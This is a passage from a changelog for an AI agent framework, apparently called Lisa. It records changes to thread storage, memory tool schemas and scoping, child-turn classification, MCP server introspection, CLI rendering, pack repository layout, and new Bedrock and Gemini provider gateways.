  `yield_question` on the thread entry when a `YieldAction` fires.
- **Why:** Lets `/resume` reconstruct the paused question directly from
  the thread, without a sidecar checkpoint.

### Changed

#### Trimmed `RecoveryRecord`

- **What:** Removed `conversation_id`, `workflow_instance_id`,
  `blocks_workflow`, and `failure_scope` from `RecoveryRecord`; removed
  `session_plan_digest` from `RecoveryIdentity`; removed `"transition"`
  from `RecoveryTargetKind`.
- **Why:** These fields were populated only by the checkpoint layer or
  carried information now derivable from the thread/workflow view.

### Changed

#### Thread storage: segmented JSONL + zstd-sealed segments

- **What:** The per-user thread store is now a three-tier lossless layout:
  an append-only active segment (`<base>.current.jsonl`), zstd-compressed
  sealed segments (`<base>.<seg_id>.jsonl.zst`), and a sparse segment
  index (`<base>.index.jsonl`). See `docs/SPEC/THREAD_STORE.md` for the
  full format spec.
- **Why:** The legacy flat `thread.jsonl` had an O(file-size) tail read
  (`read_text().splitlines()[-limit:]`) that loaded the entire history
  into memory on every turn. The segmented store bounds the active
  segment to `segment_turns` (default 256), so recent-N reads are
  O(limit) in practice. Old turns are preserved losslessly in compressed
  sealed segments and retrievable by range via `load_thread_range`.
- **Migration:** A one-time rename guard in `append_thread_entry` moves
  a legacy `<base>.jsonl` to `<base>.current.jsonl` on first write. The
  old path is never read again (hard cutover, no compat shims). The old
  shared `thread_digest.md` sidecar is orphaned (not migrated); the new
  digest is per-user at `<base>.digest.md`.
- **Config:** New env `LISA_THREAD_SEGMENT_TURNS` (default 256) controls
  the seal threshold. `LISA_THREAD_MAX_ENTRIES` (default 50) remains the
  recent-N context window and now also bounds digest segments per slice.
- **Dependency:** Added `zstandard>=0.23.0` to `lisa-host-runtime`.

### Fixed

#### `memory.*` aliases no longer surface `user_slug` to the model

- **Root cause:** the generic `memory.add` / `memory.search` /
  `memory.list` / `memory.get` / `memory.delete` synthetic aliases
  declared `user_slug` as a settable parameter in their model-facing
  input schemas (`runtime/memory_aliases.py :: _memory_schemas`). The model
  has no source of truth for the active user slug, so it was forced to
  invent one — the "I need a user_slug to run memory.search" complaint.
  The native `lisa-memory` tools (`add_memory`, `search_memory`, …)
  carried the same field and had **no `proxy_policy.ambient`** entry in
  `sdk/packs/memory/mcp_servers.yaml`, so the proxy never stripped it
  from their schemas either.
- **Fix (two surfaces, same boundary):**
  1. `runtime/memory_aliases.py :: _memory_schemas` — drop `user_slug` from
     all five generic-alias schemas. `user_slug` is an ambient identity
     field, not a model-controllable parameter.
  2. `sdk/packs/memory/mcp_servers.yaml` — add a `proxy_policy.ambient`
     block (`user_slug: user_slug`) to the `lisa-memory` server so the
     proxy strips `user_slug` from the native tools' model-facing
     schemas and injects the runtime-resolved value at dispatch time
     (top-level, since lisa-memory has no `filters` parameter and
     `structured_filters` is left false).
- **Dispatch path (unchanged):** the ambient resolver registered by
  `runtime/memory_aliases.py :: register_memory_aliases`
  (`set_ambient_resolver("user_slug", lambda: user_slug)`) supplies the
  active user. The proxy's `_apply_proxy_policy_for_server` injects it
  into outgoing arguments on both the namespaced and server-scoped
  paths, overriding any model-supplied value as defense in depth. The
  `memory.search` operation path (`recall_memory`,
  `synthesize_and_store_learning`) already passes `user_slug` explicitly
  in `parameters`, so it is unaffected.

### Added

#### Unified child-turn classification with effect receipts

- **`EffectReceipt` model** (`kernel/models.py`) — frozen Pydantic model
  carrying the `effect` kind, `capability_id`, and optional `artifact_id`
  for one side-effecting capability that executed. Collected at dispatch
  time from the capability's declared `EffectKind`, not inferred from tool
  names or response prose. The child-turn completion contract checks
  receipts, so a child that called a `mode_allowlist`-admitted write
  operation (invisible to the old `authored_allowed_*`-only detector) is
  correctly counted as having completed.
- **`BlockDiagnostic` model** (`kernel/models.py`) — structured reason
  for a blocked child turn: `reason` (capability_gate / input_guard /
  output_guard), `resolved_model_id`, `missing_capabilities`, `message`.
  Carried on `ChildTurnOutcome` when `status` is `blocked` so the parent
  surfaces the actual cause (router declined to escalate) instead of the
  old misleading "model too weak to follow the sub-turn contract" framing.
- **`ChildTurnOutcome` model and `ChildStatus` Literal** (`kernel/models.py`)
  — the single canonical child-turn result: `status`, `output_text`,
  `error_message`, `duration_ms`, `tool_call_count`, `called_tool_names`,
  `effect_receipts`, `yield_action`, `block_diagnostic`. The fork and
  delegate adapters map this to their host-facing models
  (`ForkChildResult` / `DelegationResult`).
- **`mode_completion_effects` function** (`kernel/operations/registry.py`)
  — the single canonical resolver for a mode's required side-effecting
  capabilities. Reads authored bindings plus `mode_allowlist`-admitted
  operations and tools, excluding ambient `default_available` capabilities.
  Replaces the faulty `_fork_mode_action_tool_ids` which read only
  `authored_allowed_*` and missed `mode_allowlist`-admitted ops (the
  cross-pack pattern `markdown_forge_document` uses). The advertiser
  (`build_operation_tool_schemas`) and the validator now share one source
  of truth.
- **`classify_child_turn` function** (`kernel/turn_phases/_child_turn.py`)
  — the single shared classifier called by both the fork and delegate
  paths. Fixed classification order: `blocked` → `model_yield` →
  `interrupted` → `timeout`/`error`/`cancelled` → completion-contract →
  `complete`. Replaces 130+ lines of duplicated classification logic in
  `_run_fork_child_turn` and `_default_delegate_fn`.
- **`TurnResult.effect_receipts`** field — list of `EffectReceipt`s
  collected during the turn. Threaded through the turn loop, the sub-turn
  contract briefing, and the midpoint write-nudge (which is now
  receipt-aware).
- **`ForkChildStatus` and `DelegationStatus`** gain `"blocked"` (and
  `"max_depth"` on `ForkChildStatus` for union compatibility).

#### Memory backend CRUD completion

- **`get_memory` and `delete_memory` tools** added to the `lisa-memory` MCP
  server, completing the essential CRUD subset (add / search / list / get /
  delete). Both are surface-scoped: the caller's `user_slug` +
  `workspace_id` + `memory_scope` + `surface_id` filters are applied
  server-side, so cross-surface reads and deletes by id guessing are
  impossible.
- **`memory.get` and `memory.delete` synthetic aliases** registered on the
  generic memory router (`runtime/memory_aliases.py`), routing to the
  default backend's `get_memory` / `delete_memory` native tools. The alias
  contract grows from 3 to 5; backends that don't declare a `get` or
  `delete` tool name simply don't get those aliases registered (graceful
  partial-manifest handling).
- **`SqliteMemoryStore.get_memory` and `delete_memory`** methods, scoped by
  user + workspace + memory_scope + surface_id.
- **`dispute_memory` operation simplified**: the old list-50-and-filter
  client-side hack is replaced with a direct `memory.get(id)` call.

#### MCP server introspection in the CLI/REPL

- **`/mcp` REPL command and `lisa mcp` CLI subcommand now show a full
  per-server readout**: status (warm/cold/failed), transport (the
  `runtime_kind` from `mcp_servers.yaml` — `venv_bin`, `http`, `python`,
  …), URL or command, tool count, and last error. `/mcp <server_id>` (and
  `lisa mcp <server_id>`) drill into one server's tools with name,
  description, and required schema args. Cold servers are warmed on demand
  via `pool.list_tools(allowed_server_ids={server_id})` so their tools
  appear without a full pool warm-up.
- **`McpServerHealth` extended** with `transport`, `url`, `command`,
  `tool_count`, `tool_names`, `permanently_failed`, and `restart_count`
  fields. The introspection collector (`runtime/introspect.py`) now
  reads new pool accessors (`cold_failed_ids`, `permanently_failed_ids`,
  `restart_counts`, `last_errors`, `tools_by_server`) so a cold server
  that tried and failed reports `failed` (not `cold`), and the operator
  sees *why* it is down via `last_error`.
- **`MCPClientConfig.runtime_kind`** passthrough field (a string — the
  `RuntimeKind.value`) set by `compile_mcp_config` and the in-code
  `lisa-content`/`lisa-catalog` configs. Carried as a plain string so
  `kernel.tools` does not import from `kernel.mcp_launch` (preserving the
  `mcp_launch → tools` dependency direction).
- **`MCPToolPool` captures `_last_errors`** on every connect/restart
  failure (URL-stripped and length-bounded via `_safe_exc_desc`) and
  clears them on successful connect. Five new read accessors
  (`cold_failed_ids`, `permanently_failed_ids`, `restart_counts`,
  `last_errors`, `tools_by_server`) expose the pool's existing private
  bookkeeping without adding new mutation surface.
- **Hard cutover**: the lossy `McpToolEntry = tuple[str, str, bool]` type
  alias and the 2-column `render_mcp_tools` renderer are deleted.
  `_collect_mcp_tools` now returns `(dict[str, McpServerHealth],
  dict[str, list[MCPToolSpec]])` so the render layer stops discarding
  tool descriptions and schemas.

### Removed

#### Context: legacy `context_routing` / `ContextRoutingConfig` dead code

- **`ContextRoutingConfig` and `ContextRoutingNamespaceConfig` removed**
  from `kernel/models.py`. The legacy namespace-based context broker was
  replaced by the session-owned `ContextMapper` (driven by the `context`
  block → `ContextPlan`); these classes had no remaining readers. The
  `context_routing` field on `UnifiedState` and the matching
  `context_routing=` kwarg on `runtime/state_provider.build_unified_state`
  were also removed — neither call site in `turn_hooks_builder.py` passed
  it, so it was always `None`. Context admission and ordering policy now
  lives exclusively on the session plan's `context` block, passed to the
  mapper at turn time. `ContextItem.namespace` is retained as an
  author-facing provenance label but is documented as a non-selector.

#### Memory backend: redundant `get_memories` tool

- **`get_memories` tool removed** from the `lisa-memory` MCP server. It was
  a thin presentational wrapper over `list_memories` (same query, same
  params, newline-serialized instead of JSON) with no alias target, already
  denied from the model catalog. The standalone server now exposes five
  coherent tools (add / search / list / get / delete) instead of four where
  two were redundant.

#### Kernel config: obsolete memory-store settings removed

- **`kernel/config.py` no longer defines the memory-store settings** that
  the MCP-memory cutover obsoleted (`memory_sync_batch_size`,
  `memory_final_sync_timeout_seconds`, `memory_flush_interval_seconds`,
  `memory_snapshot_interval_seconds`, `memory_embedding_dimensions`,
  `memory_recall_candidate_pool_size`, `memory_recall_recent_limit`,
  `memory_recall_lexical_limit`, `memory_recall_semantic_limit`,
  `memory_recall_final_limit`, `memory_promotion_threshold`,
  `memory_eviction_min_age_days`, `memory_eviction_default_ttl_days`,
  `memory_eviction_min_access_count`,
  `memory_eviction_max_active_per_scope`). Their entries were also dropped
  from the `_coerce_numeric_with_inline_comments` field validator so
  `kernel.config.Settings` imports cleanly again (the dangling references
  had made the whole `kernel` package unimportable under Pydantic v2).
  The active recall/auto-capture knobs (`memory_recall_enabled`,
  `memory_recall_pre_turn_limit`, `memory_recall_min_query_chars`,
  `memory_auto_capture_enabled`, `memory_auto_capture_min_salience`) are
  unchanged.

### Changed

#### Evidence freshness: expiry based on `collected_at`, no TTL

- **`freshness_expires_at` on context evidence is now the raw
  `collected_at` string** instead of `_parse_iso(collected_at)`'s
  `datetime`/`None`, which contradicted the field's `str` type and would
  raise a Pydantic validation error at construction. The TTL-based freshness
  config is gone; expiry is anchored to when evidence was collected.

#### CLI host: flowing single-column transcript replaces the four-pane layout

- **The terminal turn display is now one flowing column of transcript rows** —
  no panes, headers, or boxes. Each stage event appends (or updates) one
  left-aligned line; tool calls are one-liners that update in place as they
  complete (`→ mcp read_file(path) ✓ 400ms`).
- **The final answer is re-rendered clean on completion.** The streamed
  answer is staged during generation but never shown as the final — on
  completion the Live region tears down and a fully formatted Markdown Panel
  renders the complete answer, so it reads cleanly instead of interspersed
  with the tool calls that produced it.
- **Thinking is interspersed, collapsible segments.** A reasoning model's
  thinking becomes multiple transcript rows that interleave with the tool
  calls in arrival order (a tool/model event closes the current segment so the
  next reasoning opens a fresh one). `Esc+t` expands/collapses ALL visible
  thinking segments together; each collapsed segment shows a compact
  `▸ Thinking… N char` summary.
- **Togglable call-stats summary.** After the answer, a summary line renders
  (call count with ✓/✗, total model time, handoff note). `--debug` upgrades it
  to a per-row trajectory table so the operator can audit the full turn.
- **Three-tier detail surface for live rows.** Default is a clean view (stage
  lines + tool one-liners with status glyphs). `Esc+d` toggles a power-user
  tier that adds the graphic column back (iteration/tool pip counters,
  duration sparklines, token-flow suffixes). `--debug` selects the full
  operator rendering at construction (every bookkeeping stage event + the
  debug-context panel), so the pane-era information density survives as
  opt-in telemetry, not the default surface.
- **Differentiators kept.** The live `[mode] → handoff` transition lines and
  the fork fan-out per-child table — telemetry no competitor shows — survive
  as flowing rows. The `▾ mode · model · tokens · ms` footer is unchanged.
- **Model calls are a single in-place-updated row.** `model_call` opens a
  model row and `model_call_complete` / `model_call_failed` update it in
  place with ✓/✗ + duration — the same pattern as
  `tool_dispatch` / `tool_dispatch_complete`. Previously each model
  iteration appended two rows (one for the start, one for the complete),
  doubling the row count and splitting the status from the call it
  describes. Now one iteration = one row:
  `[mode] stage: model_call haiku #1 ✓ 340ms`.
- The `TransportCallbacks` Protocol in `runtime/callbacks.py` is untouched;
  this is a CLI render-layer cutover only (hard cutover per the project
  contract — the pane machinery is deleted, not shimmed).

### Added

#### `default_available_tools` for MCP-native tools

- **MCP-native tools can now be ambient-available to every mode**, mirroring
  the `default_available: true` flag pack `.tool.yml` tools declare. MCP-native
  tools have no pack YAML front matter (they're discovered at runtime from
  server subprocesses and keyed namespaced as `server_id.tool`), so the flag
  lives on the host manifest instead: `default_available_tools:` on each
  server entry in `mcp_servers.yaml`.
- **The host resolves the namespaced ids** (`server_id.tool`, or
  `<pack_slug>.<server_id>.tool` for pack-contributed servers) and passes
  them to the `lisa-catalog` subprocess via the `LISA_DEFAULT_MCP_TOOLS` env
  var. The SDK catalog loader (`_merge_default_capabilities`) unions them
  into every mode's `allowed_tool_ids` with the same opt-out and idempotent
  semantics as pack `default_available: true` tools. The turn-runner's
  existing MCP-tool filter admits them with no further change.
- **`lisa-storage.read_file` is now ambient-available** by default, declared
  in `runtime/mcp_servers.yaml`. Modes can read persisted artifacts
  without re-listing the tool or paying the cold-server spawn cost unless
  they actually call it. The previous delegate pack tool under
  `sdk/packs/core/tools/read_file/` is removed — `lisa-storage` stays the
  sole storage owner.

### Changed

#### `FileWorkflowInstanceStore` moved from `kernel/` to `runtime/`

- **File-backed workflow-instance store relocated from the kernel to the host
  runtime.** `FileWorkflowInstanceStore` does file I/O, holds an
  `asyncio.Lock`, and writes under the host's `data_dir` — it is a
  host-runtime implementation, not a runtime-neutral contract. This mirrors
  the existing `recovery` split (`kernel/recovery.py` contracts vs
  `runtime/recovery.py` `FileRecoveryService`) and the `approvals` split.
- **Kernel keeps only the seam.** `kernel/workflow_instance_store.py` is
  trimmed to the `WorkflowInstanceStore` Protocol; its imports drop
  `asyncio`, `json`, `os`, `Path`, and `is_complete`.
- **Hard cutover, no compat.** The implementation now lives in
  `runtime/workflow_instance_store.py`. The single non-test importer
  (`runtime/runtime.py`) and the host wiring test import from the new
  location. The seven `FileWorkflowInstanceStore` tests moved from
  `kernel/tests/test_workflow_instance.py` to
  `runtime/tests/test_workflow_instance_store.py`; the kernel test file
  no longer imports a host implementation.

#### `kernel/introspect.py` moved to `runtime/introspect.py`

- **Live introspection gatherer relocated from the kernel to the host runtime.**
  `gather_introspection` reads host-owned concrete resources (the MCP tool
  pool, turn log path, token usage path), so it is a host-runtime
  implementation, not a runtime-neutral contract. The kernel only owns the
  `IntrospectSnapshot` / `McpServerHealth` / `TokenUsageSummary` /
  `LogErrorEntry` / `OperationalHealth` models and the `introspect_fn` seam
  on `OperationExecutionContext` and `TurnRunnerTurnConfig.introspect`.
- **Hard cutover, no compat.** `kernel/introspect.py` and
  `kernel/tests/test_introspect.py` are deleted. The single non-test
  importer (`runtime/turn_hooks_builder.py`) now imports
  `from runtime.introspect import gather_introspection`. The test moved
  to `runtime/tests/test_introspect.py`. `kernel/README.md`'s Built-in
  Capabilities table drops the `introspect.py` row; the `introspect` hook
  row (seam contract) stays.

### Removed

#### Model roles and `/deep` command

The `roles` mapping, the `deep` model role, and the `/deep` host command
have been removed entirely. The router (`lisa-router`) now owns per-iteration
model selection; `mode_models.default` is the single static baseline.

- `roles:` block removed from `models.yaml`; `mode_models.default` is the
  required baseline model.
- `/deep <query>` host command removed; the router's `rules` and `fallback`
  handle escalation patterns instead.
- `RouterRequest.roles_needed` field removed; CEL rules use
  `route.required_capabilities` for capability-based routing.
- `lisa.extensions.model_roles` entry-point group removed.
- `kernel/model_roles.py` deleted.
- `default_for_roles` field removed from `ManifestModelEntry`.
- Operations that fell back to `resolve_model_fn("deep")` now use
  `"default"`.

### Added

#### Session context auto-install of required packs

A session plan can now declare install sources for required packs via
`resources.packs.auto_install`. At host boot, any required pack that is not
yet importable is installed from its declared source before content-root
discovery runs.

- Auto-install applies **only** to `resources.packs.required` (never `include`).
- Git refs **must** pin `@tag/@branch/@sha` — mandatory for auto-install
  regardless of `LISA_PACK_REQUIRE_GIT_REF`.
- Trust policy env vars (`LISA_PACK_ALLOWED_PREFIXES`,
  `LISA_PACK_GIT_ALLOW_HOSTS`, `LISA_PACK_GIT_ROOT`) are honored; a session
  context cannot override them.
- Failure of any required pack is a hard startup error.
- When at least one pack is installed, the host requests a restart so
  entry-point discovery sees the new packs on the next boot pass.

#### Per-session model manifest path

A session plan can now point at a custom `models.yaml` via
`context.models.path`. The path is resolved relative to the session-context
file's directory or as an absolute path. When omitted, the host loads
`data_dir/models.yaml` as before.

### Changed

#### CLI status line reflects mid-turn transitions (not routing)

The initial thinking-spinner stage was renamed from `routing` to `dispatch`. The separate stateless router planner was removed in a hard cutover; routing is now an emergent property of the turn loop (mode handoff happens mid-turn via `transition_stage`), so `routing` was a misnomer for the pre-pipeline phase the spinner actually covers (command parse, `start_mode` bypass, `current_mode_id` selection).

Along with the rename, the CLI status line now surfaces turn detail that was already emitted by the kernel but not rendered:

- **Active mode prefix.** Every status line is prefixed with `[mode]`, tracked live from `model_call.mode_id` and updated when a mid-turn handoff lands (`tool_dispatch_complete` with `transition="handoff"`). A `default → coding` switch is now visible on the spinner line itself.
- **Legible tool dispatch.** `tool_dispatch` renders a glyph + kind word per `tool_kind` — `→ op:`, `→ tool:`, `→ mcp:`, and `↦ transition_stage →  <target>` (or `fork (N children)`) — instead of a flat `tool_kind=…` suffix key, so the user can distinguish in-process operations, MCP calls, and mid-turn handoffs/forks at a glance.
- **Per-child fork table through `fork_complete`.** The fork fan-out's per-child table now survives `fork_complete` so the user sees *which* children succeeded/failed (`#0 coding · implement · ok`, `#1 markdown · no_tools`), not just ok/failed counts. The table is cleared on the next `start_thinking`.
- **Turn-summary footer.** A one-line footer after the response renders `▾ mode · model · tokens · elapsed`, plus a `→  <new mode>` note when the model handed off mid-turn. Sourced from `runtime.last_turn_context` and the per-turn elapsed timer.
- **Distinct dispatch spinner.** The `dispatch` phase uses a `dots2` spinner (vs the normal `dots`) so the user can tell "still deciding where this goes" from "model is generating."

Affected: `hosts/cli/transport.py` (`start_thinking`, `on_stage`, `_render_status_line`, `_render_tool_dispatch`, `_render_fork_stage`), `hosts/cli/repl.py` (`_render_turn_footer`), tests in `hosts/cli/tests/test_transport_stage.py` and the new `hosts/cli/tests/test_repl_footer.py`.

### Added

#### Exportable and default-available capabilities

- **`exportable` and `default_available` flags on operation/tool YAML.** Two pack-authored visibility flags control cross-pack capability access. `exportable: true` (default `false`) marks a capability as referenceable by modes in other packs; a foreign mode referencing a non-exported capability is rejected at startup by `validate_export_boundaries` (`kernel/operations/registry.py`). `default_available: true` (default `false`) marks a capability for ambient merge: the SDK catalog loader (`sdk/content/_catalog.py :: _merge_default_capabilities`) auto-unions the id into every mode's effective `allowed_operation_ids` / `allowed_tool_ids` before the kernel sees them, so modes inherit ambient capabilities (e.g. `recall_memory`) without re-listing them. The merge is idempotent and happens entirely in the SDK layer; the kernel's `tools_authoritative` filter is unchanged.
- **Mode-level opt-out keys: `accept_default_capabilities`, `excluded_operation_ids`, `excluded_tool_ids`.** `accept_default_capabilities: false` (default `true`) disables all ambient inheritance for a mode. `excluded_operation_ids` / `excluded_tool_ids` subtract specific ambient ids while keeping the rest. Added to `WorkflowModeConfig` (`kernel/models.py`), the FSM loader protected-keys sets, the SDK loader, and the kernel deserializer.
- **`authored_allowed_operation_ids` / `authored_allowed_tool_ids` on `WorkflowModeConfig`.** Captures the explicit front-matter allowlists before the default-available merge, so `mode_completion_effects` (`kernel/operations/registry.py`) checks only the authored set plus `mode_allowlist`-admitted capabilities — a chat-only mode that inherits `recall_memory` is not misflagged as requiring tools to complete.
- **Seeds: `recall_memory` is `exportable: true, default_available: true`; `web_search` (tool + operation) is `exportable: true` only** (search is costly, stays opt-in per mode).

### Changed

#### `search`, `markdown`, `compaction`, `letta` moved out of `sdk/packs` to external `lisa_packs` submodules

- **Four packs migrated from bundled workspace members to external packs.** `lisa-pack-search`, `lisa-pack-markdown`, `lisa-pack-compaction`, and `lisa-pack-letta` moved out of `sdk/packs/<name>` (import `sdk.packs.<name>`) to `lisa_packs/<name>/` submodules (import `lisa_packs.<name>`), each in its own `github.com/Lisa-Framework/lisa-pack-<name>` repository pinned into `lisa-framework/packs`. Import paths renamed from `sdk.packs.<name>` to `lisa_packs.<name>`; distribution names unchanged. `compaction` keeps its `from sdk.packs.checkpoint...` import because `checkpoint` stays bundled. The bundled `sdk/packs` set is now `core`, `introspect`, `memory`, `models`, `checkpoint`.
- **All four are on-demand via `/pack install`.** Removed from the framework `pyproject.toml` `[project.dependencies]` and `[tool.uv.sources]`, and from every host `pyproject.toml`. A fresh `uv sync` no longer installs them; install the ones you want with `uv pip install -e ../lisa_packs/<name>` or the in-app `/pack install lisa-pack-<name>`.
- **`lisa-pack-search` removed from `host` hard deps.** The transport-neutral runtime no longer depends on a research-personality pack; `/search` and `/discuss` are a starter-subset choice wired by the transport hosts (and now on-demand there too).
- **Test conftest repointed.** `kernel/tests/conftest_catalog.py` and `runtime/tests/conftest.py` now discover migrated packs via the sibling `lisa_packs/<name>/lisa_packs/<name>` content roots when the submodules are checked out, and omit them when absent. `kernel/tests/test_compaction_seams.py` imports the compaction factory from `lisa_packs.compaction` with `pytest.importorskip` so it skips when the pack isn't installed.

#### `lisa-pack-models` moved back into the framework; `lisa_packs` split into per-pack submodule repos

- **`lisa-pack-models` (formerly `lisa-pack-model-picker`) is now a bundled framework pack at `sdk/packs/models`.** Import path renamed from `lisa_packs.model_picker` back to `sdk.packs.models`; distribution name renamed from `lisa-pack-model-picker` to `lisa-pack-models`. Consumed as a uv workspace member (`sdk/packs/models`) rather than a path dependency. The bundled pack is seeded enabled by default.
- **`/models update <NL>` replaces `/advise-models` (hard cutover, no compat).** The `advise-models` mode and `models advise` hint are removed. `/models update` runs the `advise_models` operation directly from `handle_models_command`: it edits + validates the proposal via an LLM, writes it to `models.proposed.yaml`, then promotes it to `models.yaml` in one step. The operation's `mode_allowlist` is dropped so it runs as a host-command op from any mode. `complete_fn` is wired via `complete_live` (the same primitive `turn_hooks_builder` uses), `resolve_model_fn` via `resolve_little_lisa_model`, and storage tools via the host `mcp_tool_pool`.
- **`lisa_packs` is now a parent repo with 7 per-pack submodule repos.** `brave_search`, `cloudflare`, `coding`, `github`, `gmail`, `mem0`, and `stripe` each live in their own `github.com/Lisa-Framework/lisa-pack-<name>` repository and are pinned into `lisa_packs/<pack>/` as git submodules, preserving the `lisa_packs/<pack>/lisa_packs/<pack>/...` namespace layout. `model_picker` is removed from `lisa_packs` (it now lives in this framework tree). Existing clones of `lisa-framework/packs` must run `git submodule update --init --recursive` after pulling the split commit.

#### `route_hints` and `examples` front-matter fields removed (hard cutover)

- **`route_hints` and `examples` removed from all `_mode.md` front matter and the loader.** Both fields were vestigial from the removed separate-stateless-planner router (`kernel/router.py:plan_route`). Under the unified FSM, no runtime path read either field — they were parsed, validated, stored on `WorkflowModeConfig`, and never consumed at turn time. Removed from: all mode `_mode.md` files (`default` ×2, `learn`, `markdown`, `discuss`, `search`, `ponder`), `kernel/ipsar_fsm.py` (loader blocks + `_KERNEL_OWNED_FRONT_MATTER_KEYS`), `kernel/models.py` (`WorkflowModeConfig.route_hints` + `WorkflowModeConfig.examples` fields), `kernel/context/mcp_catalog.py`, `sdk/content/_catalog.py`, and `kernel/tests/test_catalog_loader.py`.

#### Pack repository split

- **External packs moved to `github.com/lisa-framework/packs`**: `lisa_pack_brave_search`, `lisa_pack_cloudflare`, `lisa_pack_github`, `lisa_pack_gmail`, `lisa_pack_mem0`, `lisa_pack_model_picker`, and `lisa_pack_stripe` are now in the standalone `lisa_packs` repo. Import paths renamed from `lisa_pack_*` to the shared `lisa_packs.*` namespace (e.g. `lisa_packs.cloudflare`). The framework consumes them via path dependencies (`../lisa_packs/<pack>`).
- **`lisa-pack-model-picker` moved to `../lisa_packs/model_picker`**: Moved out of the bundled `sdk/packs/model_picker` workspace member to the external `lisa_packs` repo. Import path renamed from `sdk.packs.model_picker` to `lisa_packs.model_picker`. Now consumed via a path dependency (`../lisa_packs/model_picker`) alongside the other external integration packs.

### Added

#### Coding workflow (`lisa-pack-coding`)

- Added the catalog-native local coding workflow: bounded workspace inspection, isolated Git worktrees, checked patch application, named finite checks, protected-branch commit and non-force push controls, and artifact-backed GitHub pull-request publication. Effectful steps require a host-owned exact approval and resume only the approved invocation.

#### Kernel (`lisa-harness-kernel`)

- Extension front matter support: `WorkflowModeConfig.extra_front_matter` now carries every app/pack-owned front-matter key the kernel does not interpret (e.g. `lenses` — mode perspective tags like `lens.conversation`, `lens.reflection`). The kernel owns a fixed set of front-matter keys (routing, FSM, operation bindings, workshop config) and passes everything else through opaquely as extension data. Hosts and packs read `extra_front_matter` directly; the kernel never names, validates, or curates app-owned keys, so adding a new app-owned front-matter key requires no kernel change.
- Front-matter overrides via an optional sibling `_overrides.yaml` file beside each `_mode.md`. Apps can manage extension front matter (and a small set of kernel-owned but overridable fields: `description`, `default_model`) without editing pack-owned `_mode.md` files. The boundary is a **denylist**: the kernel names only the keys it owns and protects (routing, FSM, operation bindings, workshop config); attempting to override any kernel-owned key is rejected with a startup validation error. Every other key is app/pack-owned and passes through untouched. Overrides are deep-merged on top of the authored front matter; list values replace (not concatenate).

### Changed

#### Non-core pack externalization (Phase 1 + 2)

- **Upgraded `cloudflare`, `github`, `stripe` packs to full packs**: each now includes modes (`/cloudflare`, `/github`, `/stripe` action modes), operations (`cloudflare_status`, `github_status`, `stripe_status`), content (system prompts), `get_content_root()`, and `content_roots` entry points — in addition to their existing SDK extensions (signal connectors, anomaly detectors, heartbeat context, digest sections, context evidence, refresh summary sections).
- **Added `anomalies.py` + `anomaly_detectors` entry point to `stripe` pack** (was the only pack missing this extension kind).
- **Migrated pack import paths from `sdk_packs.*` to top-level `lisa_pack_*`**: `sdk_packs.cloudflare` → `lisa_pack_cloudflare`, `sdk_packs.github` → `lisa_pack_github`, `sdk_packs.stripe` → `lisa_pack_stripe`. Each pack is now a standalone top-level Python package installable independently.
- **Moved `sdk_packs/_settings.py` to `sdk/pack_settings.py`**: the shared `OwnedSettingsSource` and `build_owned_settings_sources` helpers now live in the SDK so external packs can import them without depending on `sdk_packs`.
- **Updated root `pyproject.toml` workspace members**: `sdk_packs/cloudflare`, `sdk_packs/github`, `sdk_packs/stripe` replaced by `lisa_pack_cloudflare`, `lisa_pack_github`, `lisa_pack_stripe` top-level directories. `sdk_packs/core` and `sdk_packs/search` remain as in-repo reference implementations.
- **Pack tests**: added `test_catalog.py` to each pack verifying mode discovery, operation discovery, and operation-mode allowlist consistency.

### Added

#### MCP memory + context (Part 3)

- `lisa-context` MCP server owns the SQLite-backed memory store and context broker.
- Kernel no longer ships in-process memory stores or memory hooks; memory is MCP-only.
- Memory tools exposed over MCP: `add_memory`, `search_memory`, `list_memories`, `get_memories`.
- Context broker exposed over MCP: `broker_context` returns `ContextBrokerResponse` (packet + markdown).

#### Kernel-as-MCP servers (Part 4)

- Added four MCP server packages under `mcp_server/src/`: `lisa_context` (memory tools), `lisa_operations` (operation tools), `lisa_search` (search tools), and `lisa_surf` (surf tools).
- **`mcp_server/pyproject.toml`** updated with script entry points: `lisa-context`, `lisa-operations`, `lisa-search`, `lisa-surf`.
- **`mcp_server/tests/test_mcp_servers.py`** — 17 tests validating tool registration and in-process dispatch for all four servers.

#### AWS Bedrock gateway (Part 1.2)

- **`BedrockGateway`** class in `kernel/provider_core.py` — AWS Bedrock runtime gateway via boto3 (optional dependency). Uses the Converse API (`bedrock-runtime.converse()`) for normalized cross-model interface across Claude, Llama, Nova, and Titan. Sync boto3 calls wrapped with `asyncio.to_thread`.
- **`_build_bedrock_messages`** helper — translates OpenAI-style messages to Converse `messages[]` format: `tool`-role → `user` with `toolResult` content blocks; `assistant`+`tool_calls` → `assistant` with `text` + `toolUse` content blocks; other roles pass through.
- **`_openai_tool_to_bedrock_tool`** helper — converts `{"type":"function","function":{...}}` to Converse `{"toolSpec":{"name":...,"description":...,"inputSchema":{"json":...}}}` shape.
- **`_extract_bedrock_response`** helper — extracts text and `toolUse` blocks from Converse response into flat OpenAI-shape `tool_calls`.
- **`_extract_bedrock_usage`** helper — extracts `inputTokens`, `outputTokens`, `totalTokens` from Converse usage.
- **Optional boto3**: `BedrockGateway.__init__` raises `ImportError` with pip instructions if `boto3` is not installed. No new required dependency in `kernel/pyproject.toml`.
- **Provider routing**: `KernelProviderGatewayProvider.gateway_for("aws")` returns `BedrockGateway`.
- **`kernel/tests/test_bedrock_gateway.py`** — 11 tests covering text-only, tool-use, tool-use-only, multi-block text, tool translation, assistant+tool_calls round-trip, system prompt, usage, `supports()`, and routing. All tests stub the boto3 client.

#### Google Gemini gateway (Part 1.1)

- **`GoogleGeminiGateway`** class in `kernel/provider_core.py` — REST API gateway for Google Gemini via `httpx.AsyncClient` (no new deps). Supports text generation, tool calling (functionDeclarations → functionCall → functionResponse), system instructions (top-level `systemInstruction`), and usage extraction from `usageMetadata`.
- **`_build_gemini_contents`** helper — translates OpenAI-style messages to Gemini `contents[]` format: `user`→`"user"`, `assistant`→`"model"`, `tool`-role→`functionResponse` parts, `assistant`+`tool_calls`→`text`+`functionCall` parts.
- **`_openai_tool_to_gemini_function`** helper — converts `{"type":"function","function":{...}}` to Gemini's `{"name":...,"description":...,"parameters":...}` shape.
- **`_extract_gemini_response`** helper — extracts text parts and `functionCall` parts from Gemini response, synthesizes `gemini_call_N` IDs (Gemini has no native tool-call IDs).
- **`_extract_gemini_usage`** helper — extracts `promptTokenCount`, `candidatesTokenCount`, `totalTokenCount`, `cachedContentTokenCount` from `usageMetadata`.
- **Provider routing**: `KernelProviderGatewayProvider.gateway_for("google")` returns `GoogleGeminiGateway`.
